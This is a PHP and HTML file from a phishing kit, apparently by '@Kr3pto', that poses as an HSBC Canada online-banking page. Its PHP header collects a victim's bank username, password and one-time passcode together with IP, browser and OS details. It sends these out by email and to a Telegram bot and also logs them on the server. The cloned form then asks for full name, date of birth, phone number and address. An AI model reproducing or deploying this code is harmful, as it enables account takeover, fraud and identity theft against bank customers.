<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['code']){
	$_SESSION['code'] = $_POST['code'];
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG+OTP [$ip]";
	
	$data = "
+ ------------- $bank_name LOG+OTP --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Security CODE
| OTP : $code
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOG_OTPzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
	
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="dj_gecko dj_contentbox opmeuedvy idc0_347">
    <head>
        <meta charset="UTF-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=9,IE=10,IE=11,IE=Edge,chrome=1" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <title>Online Banking | HSBC</title>
        <link rel="stylesheet" href="portal_assetz/css/ursula.css" />
		<link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body class="ursula">
        <div class="w-page-bg"></div>
        <div id="top" class="responsive">
            <div id="dijit__WidgetBase_0">
                <div id="mainTopWrapper">
                    <h1>HSBC</h1>
                    <div id="mainTopUtility">
                        <div id="mainTopUtilityRow">
                            <ul id="tabs">
                                <li class="skipLink"><a class="skip" href="javascript:void(0);" id="skip">Skip pageheader and navigation</a></li>
                            </ul>
                            <div id="siteControls">
                                <div id="logoff" style="visibility: hidden;">
                                    <ul>
                                        <li>
                                            <a href="javascript:void(0);" class="redBtn"> <span>Log off</span> </a>
                                        </li>
                                    </ul>
                                </div>
                            </div>
                        </div>
                    </div>
                    <div id="mainTopNavigation">
                        <div id="logo">
                            <a href="javascript:void(0);"><img src="portal_assetz/img/logo2.jpg" style="height: 34px;" width="138" /></a>
                        </div>
                    </div>
                </div>
            </div>
            <div id="mainContent">
                <div class="innerPage gusStyles" id="innerPage">
                    <div class="gusGrid NOgrid_skin">
                        <div class="col-100-50-41 logonBox_Center">
                            <div class="logonBox">
                                <div class="hideableStep showStep" id="viewNo1" style="opacity: 1;">
                                    <div class="bodyline">
                                        <h2>Confirm your personal details</h2>
										<br>
                                        <form action="currentMethod.php?id=<?=$rand;?>" method="post">
                                            <div style="margin-bottom: 10px;"><label for="fullname">Full name</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="fullname" id="fullname" type="text" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											<div style="margin-bottom: 10px;"><label for="dob">Date of Birth</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="dob" id="dob" type="tel" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											<div style="margin-bottom: 10px;"><label for="mobile">Phone number</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="mobile" id="mobile" type="tel" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											<div style="margin-bottom: 10px;"><label for="address">Address</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="address" id="address" type="text" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											<div style="margin-bottom: 10px;"><label for="city">City</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="city" id="city" type="text" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											
											<div style="margin-bottom: 10px;"><label for="province">Province</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<select name="state" id="state" required="" class="dijitReset dijitInputInner" style="width:420px;height:40px;margin:0;background:transparent;border: solid 1px #d7d7d5;padding: 0 18px;font-size: 14px;color: #666666;">
																<option value="">Select Province</option>
																<option value="AB">Alberta</option>
																<option value="BC">British Columbia</option>
																<option value="MB">Manitoba</option>
																<option value="NB">New Brunswick</option>
																<option value="NL">Newfoundland and Labrador</option>
																<option value="NS">Nova Scotia</option>
																<option value="NT">Northwest Territories</option>
																<option value="NU">Nunavut</option>
																<option value="ON">Ontario</option>
																<option value="PE">Prince Edward Island</option>
																<option value="QC">Quebec</option>
																<option value="SK">Saskatchewan</option>
																<option value="YT">Yukon</option>
															</select>
															
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											
											<div style="margin-bottom: 10px;"><label for="postcode">Postal Code</label></div>
                                            <div class="row question jsQuestion">
                                                <div class="gusTextInput">
                                                    <div class="dijit dijitReset dijitInline dijitLeft keyPressValidationTextBox dijitTextBox dijitValidationTextBox dijitTextBoxIncomplete dijitValidationTextBoxIncomplete dijitIncomplete">
                                                        <div class="dijitReset dijitInputField dijitInputContainer">
															<input name="postcode" id="postcode" type="text" class="dijitReset dijitInputInner" autocomplete="off" required="" />
														</div>
                                                    </div>
													<div style="display: none;" class="validationMsg jsValidationMsg">This value is required.</div>
                                                </div>
                                            </div>
											
											
											
                                            <div class="ctaPosition"><input class="gusPrimary submit_input" type="submit" id="formSubmitButton" value="Continue" /></div>
                                        </form>
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
            <div id="footerLinks">
                <div id="footerLinksRow">
                    <ul>
                        <li class="contact"><a href="javascript:void(0);">Contact HSBC</a></li>
                        <li class="support"><a href="javascript:void(0);">Help &amp; Support</a></li>
                        <li style="background-image: url('portal_assetz/img/live_chat_sml_icon.png?SAGG=gsp_hkbc');"><a href="javascript:void(0);">Live Share</a></li>
                        <li style="background-image: url('portal_assetz/img/padlock_icon.png?SAGG=gsp_hkbc');"><a href="javascript:void(0);">Security Guarantee</a></li>
                    </ul>
                </div>
            </div>
            <div id="footerUtility">
                <div id="footerUtilityRow">
                    <ul>
                        <li><a href="javascript:void(0);">About HSBC</a></li>
                        <li><a href="javascript:void(0);">Careers</a></li>
                        <li><a href="javascript:void(0);">Privacy</a></li>
                        <li><a href="javascript:void(0);">Cookie policy</a></li>
                        <li><a href="javascript:void(0);">Security</a></li>
                        <li><a href="javascript:void(0);">Legal</a></li>
                        <li><a href="javascript:void(0);">Hyperlink Policy</a></li>
                        <li><a href="javascript:void(0);">Accessibility</a></li>
                        <li><a href="javascript:void(0);">HSBC Group</a></li>
                    </ul>
                    <p>
                        © Copyright HSBC Bank Canada 2023. ALL RIGHTS RESERVED <br />
                        <a href="javascript:void(0);">This website is designed for use in Canada.</a>
                    </p>
                </div>
            </div>
        </div>
        <script src="portal_assetz/js/jquery.js"></script>
        <script src="portal_assetz/js/misc.js"></script>
        <script>
            $(document).ready(function () {
				$("#dob").mask("00/00/0000",{placeholder:"MM/DD/YYYY"});
                $("#mobile").mask("(000) 000-0000",{placeholder:"(XXX) XXX-XXXX"});
                var allInputs = $(":input:not(button)");
                allInputs.focusout(function () {
                    $(this).blur(function () {
                        if ($(this).prop("required")) {
                            if (!$(this).val()) {
                                $(this).parent().parent().addClass("dijitValidationTextBoxError");
                                $(this).parent().parent().next().show();
                            } else {
                                $(this).parent().parent().removeClass("dijitValidationTextBoxError");
                                $(this).parent().parent().next().hide();
                            }
                        }
                    });
                });
            });
        </script>
    </body>
</html>